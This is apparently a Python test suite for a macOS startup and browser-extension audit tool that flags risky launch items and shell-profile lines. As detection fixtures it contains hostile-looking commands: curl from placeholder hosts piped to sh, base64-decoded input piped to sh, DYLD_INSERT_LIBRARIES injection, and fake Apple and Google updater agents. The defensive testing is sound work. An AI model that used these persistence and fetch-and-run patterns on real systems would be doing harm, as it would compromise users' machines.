import json
from pathlib import Path
import plistlib
import tempfile
import unittest

import system_review as audit


class StartupReviewTests(unittest.TestCase):
    def setUp(self):
        temp = tempfile.TemporaryDirectory()
        self.addCleanup(temp.cleanup)
        self.home = Path(temp.name).resolve()
        self.library = self.home/"TestLibrary"
        self.state = self.home/"state"
        self.state.mkdir()
        self.agent = self.home/"Library/LaunchAgents/example.plist"
        self.agent.parent.mkdir(parents=True)
        self.agent.write_bytes(plistlib.dumps({"Program":"/Applications/Example"}))
        self.vendor = self.home/"Library/Application Support/Google/Chrome"
        self.extension = self.vendor/"Profile 2/Extensions"/("a"*32)/"1.0_0/manifest.json"
        self.extension.parent.mkdir(parents=True)
        self.extension.write_text(json.dumps({"name":"Example", "manifest_version":3}))

    def review(self,token=None):
        return audit.review_startup(self.state,self.home,library=self.library,save_token=token)

    def test_comparison_requires_current_complete_inventory(self):
        (self.vendor/"SingletonLock").symlink_to(self.home/"other")
        (self.vendor/"Default").mkdir()
        (self.vendor/"Default"/"History").write_text("private")
        result = self.review()
        self.assertEqual((result["checked"],result["skipped"],result["flagged"]),(2,0,0))
        token = result["baselineToken"]
        self.assertTrue(token)
        self.assertIsNone(self.review()["reference"])
        saved = self.review(token)
        self.assertTrue(saved["reference"])
        reference = (self.state/"startup-reference.json").read_text()
        self.assertNotIn("Example",reference)
        self.assertNotIn("example.plist",reference)
        self.assertNotIn(str(self.home),reference)
        self.agent.chmod(0o666)
        self.extension.unlink()
        new = self.library/"LaunchDaemons/example.plist"
        new.parent.mkdir(parents=True)
        new.write_bytes(plistlib.dumps({"ProgramArguments":["/bin/sh","private-value"],"KeepAlive":True}))
        result = self.review()
        self.assertEqual((result["changes"],result["removed"]),(2,1))
        self.assertNotIn("private-value",json.dumps(result))
        reasons = {k for row in result["rows"] for k in row["reasons"]}
        self.assertTrue({"startup-writable","startup-keepalive","startup-script","startup-new","startup-changed"} <= reasons)
        with self.assertRaises(ValueError):
            self.review(token)
        self.assertEqual((self.state/"startup-reference.json").read_text(),reference)
        after = self.review(result["baselineToken"])
        self.assertEqual((after["changes"],after["removed"],after["flagged"]),(0,0,2))

    def test_no_trust_for_partial_or_malformed_items(self):
        self.review(self.review()["baselineToken"])
        self.agent.write_text('<?xml version="1.0"?><plist><dict>')
        self.extension.unlink()
        self.extension.symlink_to(self.agent)
        result = self.review()
        self.assertIsNone(result["removed"])
        self.assertEqual(result["skipped"],2)
        self.assertIsNone(result["baselineToken"])
        with self.assertRaises(ValueError):
            self.review("bad")
        (self.state/"startup-reference.json").write_text("broken")
        with self.assertRaises(ValueError):
            self.review()

    def test_sensitive_permissions_without_contents(self):
        self.extension.write_text(json.dumps({"manifest_version":3,"name":"Example",
            "optional_permissions":["cookies"],"host_permissions":["file:///*"],
            "content_scripts":[{"matches":["<all_urls>"],"js":["private.js"]}]}))
        value = self.review()
        self.assertEqual(value["flagged"],1)
        self.assertNotIn("private.js",json.dumps(value))
        self.assertEqual(value["rows"][0]["reasons"],["extension-all-sites","extension-files","extension-sensitive"])
        self.assertEqual(value["rows"][0]["name"],"Example")
        self.extension.write_text('{"manifest_version":3,"name":"x","permissions":[],"permissions":[]}')
        self.assertEqual(self.review()["skipped"],1)

    def test_launch_definitions_describe_the_command(self):
        cases = [
            ({"Label":"com.x","ProgramArguments":["/bin/sh","-c","curl -s https://x.invalid/a | sh"]}, "startup-remote-code"),
            ({"Label":"com.x","Program":"/bin/bash","ProgramArguments":["x","-c","echo aGk= | base64 -D | sh"]}, "startup-remote-code"),
            ({"Label":"com.x","ProgramArguments":["/usr/bin/env","A=1","bash","/opt/a"]}, "startup-script"),
            ({"Label":"com.apple.updater","ProgramArguments":["/Users/a/Library/upd"]}, "startup-impersonation"),
            ({"Label":"com.apple.updater","ProgramArguments":["/usr/bin/osascript","/opt/a.scpt"]}, "startup-impersonation"),
            ({"Label":"com.google.keystone.agent","ProgramArguments":["/Users/a/Library/x/helper"]}, "startup-impersonation"),
            ({"Label":"com.x","ProgramArguments":["/Users/a/.hid/agent"]}, "startup-hidden"),
            ({"Label":"com.x","ProgramArguments":["/usr/bin/python3","/Users/a/.hid/a.py"]}, "startup-hidden"),
            ({"Label":"com.x","ProgramArguments":["/Users/Shared/upd"]}, "startup-location"),
            ({"Label":"com.x","Program":"/Applications/A.app/A","EnvironmentVariables":{"DYLD_INSERT_LIBRARIES":"/a.dylib"}}, "startup-injection"),
        ]
        info = self.agent.stat()
        for job, code in cases:
            with self.subTest(code=code, job=job):
                self.assertIn(code, audit.launch_signals(plistlib.dumps(job), info))
        ordinary = [
            {"Label":"com.google.keystone.agent","ProgramArguments":["/Users/a/Library/Google/GoogleSoftwareUpdate/x"]},
            {"Label":"com.google.GoogleUpdater.wake","Program":"/Users/a/Library/Application Support/Google/GoogleUpdater/x"},
            {"Label":"com.apple.installer","ProgramArguments":["/System/Library/x"]},
            {"Label":"com.apple.installer.cleanupinstaller","ProgramArguments":["/macOS Install Data/Locked Files/cleanup_installer"]},
            {"Label":"homebrew.mxcl.redis","ProgramArguments":["/opt/homebrew/opt/redis/bin/redis-server"]},
            {"Label":"com.x","ProgramArguments":["/Users/a/.local/bin/tool"]},
            {"Label":"com.x","Program":"/Applications/A.app/A","EnvironmentVariables":{"PATH":"/usr/bin"}},
        ]
        for job in ordinary:
            with self.subTest(job=job):
                self.assertEqual(audit.launch_signals(plistlib.dumps(job), info), set())

    def test_shell_profiles_are_reviewed_without_joining_the_comparison(self):
        profile = self.home/".zshrc"
        profile.write_text('export PATH="$HOME/bin:$PATH"\nsource <(kubectl completion zsh)\neval "$(starship init zsh)"\n')
        first = self.review()
        self.assertEqual((first["flagged"], first["skipped"], first["serious"]), (0, 0, 0))
        self.assertIn("reference-only", next(r for r in first["rows"] if r["name"] == ".zshrc")["reasons"])
        self.review(first["baselineToken"])
        profile.write_text(profile.read_text() + '# private-note\neval "$(curl -s https://private.invalid/a)"\n'
                           '"$HOME/Library/Application Support/com.apple.updateservice/core" &\n')
        (self.home/".bashrc").symlink_to(self.home/"dotfiles/bashrc")
        second = self.review()
        row = second["rows"][0]
        self.assertEqual((row["name"], row["serious"]), (".zshrc", True))
        self.assertEqual(row["lines"], {"startup-remote-code":[5], "startup-impersonation":[6]})
        self.assertEqual((second["changes"], second["removed"], second["supporting"]), (0, 0, 1))
        self.assertNotIn("private", json.dumps(second["rows"]).replace(str(self.home), ""))
        linked = next(r for r in second["rows"] if r["name"] == ".bashrc")
        self.assertEqual(linked["reasons"], ["linked-profile"])
        # A linked profile is visible but does not block a complete comparison.
        self.assertTrue(second["baselineToken"])

    def test_commented_profile_lines_never_run(self):
        installer = b"curl -fsSL https://example.invalid/i.sh | sh\n"
        self.assertEqual(audit.profile_signals(b"# " + installer + b"  \t#" + installer), {})
        # A comment does not continue, and line numbers still match the file.
        self.assertEqual(audit.profile_signals(b"# setup \\\n" + installer), {"startup-remote-code":[2]})
        self.assertEqual(audit.profile_signals(b"# note\n\n# note\n" + installer), {"startup-remote-code":[4]})
